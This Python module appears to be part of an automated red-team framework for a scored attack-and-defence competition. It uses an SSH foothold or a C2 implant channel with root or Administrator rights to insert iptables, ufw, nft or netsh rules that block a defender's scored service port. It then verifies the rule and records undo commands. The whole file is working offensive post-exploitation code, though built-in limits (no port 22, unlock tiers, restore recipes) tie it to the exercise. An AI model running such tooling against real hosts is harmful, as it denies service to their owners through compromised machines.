"""block_port — drop a scored check port with a local firewall rule; only a rule read back from the box becomes an impact."""

import re
import shlex

from ..errors import PolicyError, TransportError
from . import artifactnames as names_mod
from .base import Effect, Result, can_root, register, root_cmd
from .takedown import windows_admin

LINUX_MECHANISMS = (("iptables", "i"), ("ufw", "u"), ("nft", "n"))
WINDOWS_MARKER = "TLALOC_BLOCK"

# Blocking our own access path is a self-lockout, exactly like stopping sshd.
OWN_ACCESS_PORTS = (22,)

_MARKERS = re.compile(r"([a-z]+)=(\d+)")


def run_root_script(ctx, ip, fh, script, timeout=60):
    return ctx.ssh.ssh(ip, fh["user"], fh.get("password") or "",
                       root_cmd(f"sh -c {shlex.quote(script)}", fh),
                       timeout=timeout, key_path=fh.get("key_path"))


def add_script(port, table, chain):
    return (
        f"iptables -I INPUT -p tcp --dport {port} -j REJECT 2>/dev/null; "
        f"echo i=$?; "
        f"ufw insert 1 deny {port}/tcp 2>/dev/null; echo u=$?; "
        f"nft add table inet {table} 2>/dev/null; "
        f"nft 'add chain inet {table} {chain} "
        f"{{ type filter hook input priority -10 ; }}' 2>/dev/null; "
        f"nft add rule inet {table} {chain} tcp dport {port} reject "
        f"2>/dev/null; echo n=$?"
    )


def verify_script(port, table, chain):
    return (
        f"iptables -C INPUT -p tcp --dport {port} -j REJECT >/dev/null 2>&1 "
        f"&& echo vi=1 || echo vi=0; "
        f"ufw status 2>/dev/null | grep -qE '^{port}/tcp[[:space:]]+(DENY|REJECT)' "
        f"&& echo vu=1 || echo vu=0; "
        f"if nft list chain inet {table} {chain} 2>/dev/null | grep -q 'hook input' "
        f"&& nft list chain inet {table} {chain} 2>/dev/null | grep -q 'dport {port}'; "
        f"then echo vn=1; else echo vn=0; fi"
    )


def undo_command(mechanism, port, table):
    if mechanism == "iptables":
        return f"iptables -D INPUT -p tcp --dport {port} -j REJECT"
    if mechanism == "ufw":
        return f"ufw delete deny {port}/tcp"
    return f"nft delete table inet {table}"


def windows_add(port, rule):
    return (f"netsh advfirewall firewall add rule name={rule} dir=in "
            f"action=block protocol=TCP localport={port}")


def windows_verify(port, rule):
    return (f"$o = netsh advfirewall firewall show rule name={rule} 2>$null; "
            f"if ($o -match '{rule}' -and $o -match 'Block' -and $o -match '{port}') "
            f"{{ '{WINDOWS_MARKER}=ok' }} else {{ '{WINDOWS_MARKER}=no' }}")


def windows_undo(rule):
    return f"netsh advfirewall firewall delete rule name={rule}"


def _artifact(ip, detail, paths=None):
    return {"ip": ip, "kind": "impact-block_port", "detail": detail,
            "check_cmd": None, "paths": list(paths or [])}


@register
class BlockPort(Effect):
    id = "block_port"
    name = "firewall-drop a scored port"
    description = (
        "Insert a local firewall block for a scored port check so the scoring "
        "probe fails while the daemon stays up — use it for a pin that is a bare "
        "port check (intel's score_only pins), where a takedown has no unit to "
        "stop. Linux (root): iptables REJECT, else ufw, else an nft table of our "
        "own; Windows (Administrator): a netsh advfirewall block rule. The "
        "mechanism that actually holds is verified on the box before the impact "
        "is claimed, and the restore recipe names it and its drawn rule name. "
        "Refuses port 22 (our own path) unless allow_ssh=true.")
    params = {
        "ip": {"type": "str", "required": True, "desc": "target box"},
        "port": {"type": "int", "required": True,
                 "desc": "scored TCP check port to drop"},
        "display": {"type": "str",
                    "desc": "the scoreboard's name for the pin (from intel)"},
        "allow_ssh": {"type": "str",
                      "desc": "'true' to allow blocking port 22 — off by default, "
                              "because that is our own access path"},
        "access": {"type": "enum", "choices": ["ssh", "c2"],
                   "desc": "execution path: ssh foothold (default) or the live C2 channel"},
    }
    tags = frozenset({"pressure", "impacty"})
    needs = {"foothold": True, "root": False, "c2": False, "os": "any"}
    failure_scope = "port"

    def check(self, ctx, params):
        super().check(ctx, params)
        ip = params["ip"]
        port = int(params["port"])
        if not 1 <= port <= 65535:
            raise PolicyError(f"block_port: {port} is not a TCP port")
        fh = ctx.world.foothold(ip)
        if fh.get("windows"):
            if not windows_admin(fh):
                raise PolicyError(f"block_port needs an Administrator foothold "
                                  f"on {ip}")
        elif not can_root(fh):
            raise PolicyError(f"block_port needs a root path on {ip} — escalate first")
        if port in OWN_ACCESS_PORTS and not self._allow_ssh(params):
            raise PolicyError("refusing to block port 22 — that is our own access "
                              "path (allow_ssh=true to override)")
        if (params.get("access") or "ssh") == "c2" and ctx.c2 is None:
            raise PolicyError("C2 access requested but no C2 client is available")
        policy = getattr(ctx, "policy", None)
        if policy is not None:
            if not policy.unrecoverable_unlocked():
                raise PolicyError(
                    "block_port is an unrecoverable move — locked until the second "
                    "half or the tier that unlocks it")
            ok, why = policy.can_impact(ctx.intel.team_of(ip))
            if not ok:
                raise PolicyError(why)
        if ctx.world.failure_count(self.id, ip, port) >= 2:
            raise PolicyError(f"block_port already failed twice on {ip}:{port} — "
                              "inspect the box instead of re-running")

    @staticmethod
    def _allow_ssh(params):
        return str(params.get("allow_ssh", "")).lower() == "true"

    def run(self, ctx, params):
        ip, port = params["ip"], int(params["port"])
        display = params.get("display") or f"tcp/{port}"
        fh = ctx.world.foothold(ip)
        if fh is None:
            return Result(False, f"no foothold on {ip}")
        if port in OWN_ACCESS_PORTS and not self._allow_ssh(params):
            return Result(False, "refusing to block port 22 — that is our own "
                                 "access path (allow_ssh=true to override)")
        mode = names_mod.mode_from_cfg(ctx.cfg)
        access = params.get("access") or "ssh"
        if fh.get("windows"):
            return self._windows(ctx, ip, fh, port, display, mode, access=access)

        if not can_root(fh):
            return Result(False, f"no root path on {ip} — privesc first")
        if access == "c2":
            return self._linux_via_c2(ctx, ip, port, display, mode)
        names = names_mod.block_names(ctx.world, rng=ctx.rng, mode=mode)
        table, chain = names["table"], names["chain"]

        rc, out, err = run_root_script(ctx, ip, fh, add_script(port, table, chain))
        added = _MARKERS.findall(out or "")
        inserted = [name for name, marker in LINUX_MECHANISMS
                    if dict(added).get(marker) == "0"]
        if not inserted:
            return Result(False, f"no firewall mechanism accepted the rule on {ip} "
                                 f"(rc={rc}): {(err or out or '').strip()[:200]}")

        rc, out, err = run_root_script(ctx, ip, fh,
                                       verify_script(port, table, chain), timeout=45)
        seen = dict(_MARKERS.findall(out or ""))
        holding = [name for name, marker in LINUX_MECHANISMS
                   if seen.get(f"v{marker}") == "1"]
        if not holding:
            # Objective not met -> ok=False, but the accepted rule is real: its undo is recorded (installed=True). A missing `-D` leaves blue blocked after the event.
            detail = (f"tcp/{port} block did not hold on {ip} — a rule was inserted "
                      f"({inserted}) but no mechanism reports it: "
                      f"{(err or out or '').strip()[:200]}")
            recipe = [f"# block_port on {ip}: a rule was accepted but not verified — "
                      "undo it to be safe"]
            recipe += [undo_command(m, port, table) for m in inserted]
            return Result(False, detail, restore={"recipe": recipe, "secrets": None},
                          artifacts=[_artifact(
                              ip, f"tcp/{port} ({display}) inserted via {inserted} on "
                                  f"{ip} but NOT verified as blocking")],
                          installed=True)

        mechanism = holding[0]
        detail = (f"tcp/{port} ({display}) blocked on {ip} via {mechanism}")
        if mechanism == "nft":
            detail += f" (table inet {table})"
        ctx.world.note(ip, f"impact: {detail}")
        recipe = [f"# block_port on {ip}: undo the rule(s) this activation added"]
        recipe += [undo_command(m, port, table) for m in holding]
        recipe += [f"# {m}: inserted but NOT enforcing — undo it too: "
                   f"{undo_command(m, port, table)}"
                   for m in inserted if m not in holding]
        return Result(True, detail,
                      impact={"ip": ip, "service": display, "mode": "block_port",
                              "detail": detail, "port": port},
                      restore={"recipe": recipe, "secrets": None},
                      artifacts=[_artifact(
                          ip, f"{detail}; unblock: "
                              f"{undo_command(mechanism, port, table)}")])

    def _windows(self, ctx, ip, fh, port, display, mode, access="ssh"):
        if not windows_admin(fh):
            return Result(False, f"block_port needs an Administrator foothold on {ip}")
        rule = names_mod.block_names(ctx.world, rng=ctx.rng, mode=mode,
                                     windows=True)["rule"]
        if access == "c2":
            return self._windows_via_c2(ctx, ip, port, display, rule, "access=c2")
        try:
            rc, out, err = ctx.ssh.ssh_ps(ip, fh["user"], fh.get("password") or "",
                                          windows_add(port, rule), timeout=60,
                                          key_path=fh.get("key_path"))
        except TransportError as exc:
            return self._windows_via_c2(ctx, ip, port, display, rule, f"ssh add: {exc}")
        if rc != 0:
            return Result(False, f"netsh rc={rc}: {(err or out or '').strip()[:200]}")
        try:
            rc, out, err = ctx.ssh.ssh_ps(ip, fh["user"], fh.get("password") or "",
                                          windows_verify(port, rule), timeout=45,
                                          key_path=fh.get("key_path"))
        except TransportError as exc:
            return self._windows_via_c2(ctx, ip, port, display, rule,
                                        f"ssh verify: {exc}", rule_may_exist=True)
        if f"{WINDOWS_MARKER}=ok" not in (out or ""):
            detail = (f"tcp/{port} block did not hold on {ip} — rule {rule} is not "
                      f"reporting Block: {(err or out or '').strip()[:200]}")
            return Result(False, detail,
                          restore={"recipe": [
                              f"# block_port on {ip}: the rule was accepted but not "
                              "verified — delete it to be safe",
                              windows_undo(rule)], "secrets": None},
                          artifacts=[_artifact(
                              ip, f"tcp/{port} ({display}) inserted as rule {rule} on "
                                  f"{ip} but NOT verified as blocking")],
                          installed=True)
        detail = f"tcp/{port} ({display}) blocked on {ip} via netsh rule {rule}"
        ctx.world.note(ip, f"impact: {detail}")
        return Result(True, detail,
                      impact={"ip": ip, "service": display, "mode": "block_port",
                              "detail": detail, "port": port},
                      restore={"recipe": [
                          f"# block_port on {ip}: undo the rule this activation added",
                          windows_undo(rule)],
                          "secrets": None},
                      artifacts=[_artifact(
                          ip, f"{detail}; unblock: {windows_undo(rule)}")])

    def _linux_via_c2(self, ctx, ip, port, display, mode):
        if ctx.c2 is None:
            return Result(False, "C2 access requested but no C2 client is available",
                          data={"access": "c2"})
        from .implant_channel import box_id_for
        box_id = box_id_for(ctx, ip)
        timeout = int((ctx.cfg.get("c2") or {}).get("task_timeout_sec", 120) or 120)
        names = names_mod.block_names(ctx.world, rng=ctx.rng, mode=mode)
        table, chain = names["table"], names["chain"]
        try:
            add = ctx.c2.task(box_id, add_script(port, table, chain), timeout=timeout)
            ver = ctx.c2.task(box_id, verify_script(port, table, chain), timeout=timeout)
        except Exception as exc:
            return Result(False, f"C2 tasking failed: {type(exc).__name__}: {exc}",
                          data={"access": "c2"})
        if not (add.get("ok") and ver.get("ok")):
            detail = add.get("detail") or ver.get("detail") or "task failed"
            return Result(False, f"C2 {box_id}: {detail}"[:300], data={"access": "c2"})
        aout = str(add.get("output") or "")
        added = dict(_MARKERS.findall(aout))
        inserted = [name for name, marker in LINUX_MECHANISMS
                    if added.get(marker) == "0"]
        if not inserted:
            return Result(False, f"no firewall mechanism accepted the rule on {ip} "
                                 f"via C2: {(aout or add.get('detail') or '').strip()[:200]}",
                          data={"access": "c2"})
        seen = dict(_MARKERS.findall(str(ver.get("output") or "")))
        holding = [name for name, marker in LINUX_MECHANISMS
                   if seen.get(f"v{marker}") == "1"]
        if not holding:
            detail = (f"tcp/{port} block did not hold on {ip} via C2 — a rule was "
                      f"inserted ({inserted}) but no mechanism reports it")
            recipe = [f"# block_port on {ip}: a rule was accepted but not verified — "
                      "undo it to be safe"]
            recipe += [undo_command(m, port, table) for m in inserted]
            return Result(False, detail, data={"access": "c2"},
                          restore={"recipe": recipe, "secrets": None},
                          artifacts=[_artifact(
                              ip, f"tcp/{port} ({display}) inserted via {inserted} on "
                                  f"{ip} but NOT verified as blocking")],
                          installed=True)
        mechanism = holding[0]
        detail = f"tcp/{port} ({display}) blocked on {ip} via {mechanism} (C2)"
        ctx.world.note(ip, f"impact: {detail}")
        recipe = [f"# block_port on {ip}: undo the rule(s) this activation added"]
        recipe += [undo_command(m, port, table) for m in holding]
        return Result(True, detail, data={"access": "c2"},
                      impact={"ip": ip, "service": display, "mode": "block_port",
                              "detail": detail, "port": port},
                      restore={"recipe": recipe, "secrets": None},
                      artifacts=[_artifact(
                          ip, f"{detail}; unblock: {undo_command(mechanism, port, table)}")])

    def _windows_via_c2(self, ctx, ip, port, display, rule, cause, rule_may_exist=False):
        undo = {"recipe": [f"# block_port on {ip}: undo the rule this activation added",
                           windows_undo(rule)], "secrets": None}
        if ctx.c2 is None:
            if rule_may_exist:
                return Result(False, f"{cause}; rule {rule} was accepted but cannot be "
                                     "verified — no C2 layer", restore=undo, installed=True)
            return Result(False, f"{cause}; no C2 layer to fall back to")
        from .implant_channel import box_id_for
        box_id = box_id_for(ctx, ip)
        timeout = int((ctx.cfg.get("c2") or {}).get("task_timeout_sec", 120) or 120)
        try:
            added = ctx.c2.task(box_id, windows_add(port, rule), timeout=timeout)
            verified = ctx.c2.task(box_id, windows_verify(port, rule), timeout=timeout)
        except Exception as exc:             # a C2 fault is a failed mechanism, not a crash
            return Result(False, f"{cause}; c2 tasking failed: {type(exc).__name__}: {exc}",
                          restore=undo if rule_may_exist else None,
                          installed=True if rule_may_exist else None)
        output = str(verified.get("output") or "")
        if f"{WINDOWS_MARKER}=ok" not in output:
            detail = (f"tcp/{port} ({display}) block did not hold on {ip} — C2 rule {rule} "
                      f"is not reporting Block: "
                      f"{(output or added.get('output') or '').strip()[:200]}")
            return Result(False, detail, restore=undo,
                          artifacts=[_artifact(
                              ip, f"tcp/{port} ({display}) inserted as rule {rule} on "
                                  f"{ip} but NOT verified as blocking")],
                          installed=bool(added.get("task_id")))
        detail = f"tcp/{port} ({display}) blocked on {ip} via C2 netsh rule {rule}"
        ctx.world.note(ip, f"impact: {detail}")
        return Result(True, detail,
                      impact={"ip": ip, "service": display, "mode": "block_port",
                              "detail": detail, "port": port},
                      restore=undo,
                      artifacts=[_artifact(
                          ip, f"{detail}; unblock: {windows_undo(rule)}")])
